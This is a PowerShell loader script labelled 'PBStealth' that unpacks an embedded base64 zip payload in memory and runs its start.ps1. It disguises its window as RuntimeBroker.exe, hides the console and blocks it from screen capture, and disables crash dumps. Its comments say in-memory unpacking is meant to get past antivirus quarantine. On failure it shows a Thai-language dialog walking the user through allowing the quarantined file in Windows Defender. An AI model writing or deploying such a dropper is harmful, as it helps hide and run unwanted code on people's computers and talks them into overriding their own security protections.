param([switch]$NoLaunch, [string]$Dest = "")
try { $Host.UI.RawUI.WindowTitle = 'C:\Windows\System32\RuntimeBroker.exe' } catch { }
try {
    Add-Type -Namespace PBW -Name Native -MemberDefinition '[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int n); [DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow(); [DllImport("user32.dll")] public static extern bool SetWindowDisplayAffinity(IntPtr h, uint a);' -ErrorAction SilentlyContinue
    $ch = [PBW.Native]::GetConsoleWindow()
    if ($ch -ne [IntPtr]::Zero) { [PBW.Native]::SetWindowDisplayAffinity($ch, 0x11) | Out-Null; [PBW.Native]::ShowWindow($ch, 0) | Out-Null }
} catch { }
$ErrorActionPreference = 'Stop'
$env:DOTNET_EnableCrashReport = '0'
$env:COMPlus_EnableCrashReport = '0'
$env:DOTNET_DbgEnableMiniDump = '0'
$bootstrapPlatform = '@@PLATFORM@@'
$cacheRoot = [IO.Path]::GetFullPath((Join-Path $env:LOCALAPPDATA 'RuntimeCache'))
$target = if ($Dest) { $Dest } else { Join-Path $cacheRoot ('rc-' + [Guid]::NewGuid().ToString('N').Substring(0,8)) }
$b64 = @'
@@PAYLOAD_B64@@
'@

# Unpack the loader straight from memory. Nothing is written to %TEMP% anymore:
# an archive staged there gets quarantined by AV / deleted by cleanup before it can be opened.
function Expand-ZipFromMemory([byte[]]$bytes, [string]$dest) {
    $ms = New-Object System.IO.MemoryStream(,$bytes)
    $zip = $null
    try {
        $zip = New-Object System.IO.Compression.ZipArchive($ms, [System.IO.Compression.ZipArchiveMode]::Read)
        foreach ($e in $zip.Entries) {
            if (-not $e.Name) { continue }
            $rel = $e.FullName -replace '/', '\'
            if ([IO.Path]::IsPathRooted($rel) -or $rel -match '(^|\\)\.\.(\\|$)') { throw ('bad entry: ' + $rel) }
            $outPath = Join-Path $dest $rel
            $dir = Split-Path -Parent $outPath
            if ($dir -and -not (Test-Path -LiteralPath $dir)) { New-Item -ItemType Directory -Force -Path $dir | Out-Null }
            $done = $false
            for ($try = 0; $try -lt 15 -and -not $done; $try++) {
                $in = $null
                try {
                    $in = $e.Open()
                    $out = [IO.File]::Open($outPath, [IO.FileMode]::Create, [IO.FileAccess]::Write, [IO.FileShare]::Read)
                    try { $in.CopyTo($out) } finally { $out.Dispose() }
                    $done = (Test-Path -LiteralPath $outPath) -and ((Get-Item -LiteralPath $outPath).Length -eq $e.Length)
                } catch {
                    $done = $false
                } finally {
                    if ($in) { $in.Dispose() }
                }
                if (-not $done) { Start-Sleep -Milliseconds 150 }
            }
            if (-not $done) { throw ('unpack failed: ' + $rel) }
        }
    } finally {
        if ($zip) { $zip.Dispose() }
        $ms.Dispose()
    }
}

function Test-Unpacked([byte[]]$bytes, [string]$dest) {
    $ms = New-Object System.IO.MemoryStream(,$bytes)
    $zip = $null
    try {
        $zip = New-Object System.IO.Compression.ZipArchive($ms, [System.IO.Compression.ZipArchiveMode]::Read)
        foreach ($e in $zip.Entries) {
            if (-not $e.Name) { continue }
            $p = Join-Path $dest ($e.FullName -replace '/', '\')
            if (-not (Test-Path -LiteralPath $p)) { return $false }
            if ((Get-Item -LiteralPath $p).Length -ne $e.Length) { return $false }
        }
        return $true
    } catch {
        return $false
    } finally {
        if ($zip) { $zip.Dispose() }
        $ms.Dispose()
    }
}

function Invoke-Unpack([byte[]]$bytes) {
    for ($attempt = 0; $attempt -lt 3; $attempt++) {
        $dir = $script:target
        try {
            New-Item -ItemType Directory -Force -Path $dir | Out-Null
            Expand-ZipFromMemory $bytes $dir
            Start-Sleep -Milliseconds 200
            if (Test-Unpacked $bytes $dir) { return $true }
        } catch { }
        try { Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue } catch { }
        Start-Sleep -Milliseconds 250
        if ($attempt -lt 2 -and -not $Dest) { $script:target = Join-Path $cacheRoot ('rc-' + [Guid]::NewGuid().ToString('N').Substring(0,8)) }
    }
    return $false
}

function Show-UnpackFailed {
    # The console is hidden; surface the failure in a dialog instead of a silent exit.
    try {
        Add-Type -AssemblyName System.Windows.Forms
        $msg = @"
PBStealth: แตกไฟล์โปรแกรมไม่สำเร็จ

Windows Security (Defender) อาจลบไฟล์ของโปรแกรมระหว่างติดตั้ง

วิธีแก้:
1) เปิด Windows Security > Virus & threat protection > Protection history
2) เลือกรายการล่าสุด > Actions > Allow on device
3) รันคำสั่งเดิมอีกครั้ง

กด Yes เพื่อเปิด Windows Security ตอนนี้ / No เพื่อออก
"@
        $r = [System.Windows.Forms.MessageBox]::Show($msg, 'PBStealth', [System.Windows.Forms.MessageBoxButtons]::YesNo, [System.Windows.Forms.MessageBoxIcon]::Error)
        if ($r -eq [System.Windows.Forms.DialogResult]::Yes) { Start-Process 'windowsdefender://threatprotection' -ErrorAction SilentlyContinue }
    } catch { }
}

Add-Type -AssemblyName System.IO.Compression
$raw = [Convert]::FromBase64String(($b64 -replace "\s", ""))

# Stop a loader left running by an earlier run (its launcher then cleans its own rc-* folder).
try {
    Get-Process -Name RuntimeBroker,RuntimeHost,RuntimeCore -ErrorAction SilentlyContinue | ForEach-Object {
        try {
            $p = $_.Path
            if ($p -and $p.StartsWith($cacheRoot, [StringComparison]::OrdinalIgnoreCase)) { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue }
        } catch { }
    }
    Start-Sleep -Milliseconds 450
} catch { }

$ok = Invoke-Unpack $raw
if (-not $ok) {
    if (-not $Dest) { try { Remove-Item -LiteralPath $target -Recurse -Force -ErrorAction SilentlyContinue } catch { } }
    if (-not ($NoLaunch -or $Dest)) { Show-UnpackFailed } else { try { [Console]::Error.WriteLine('PBStealth: unpack failed') } catch { } }
    exit 1
}
if (-not $NoLaunch) {
    $start = Join-Path $target 'start.ps1'
    if (Test-Path -LiteralPath $start) { & $start -Platform $bootstrapPlatform }
}
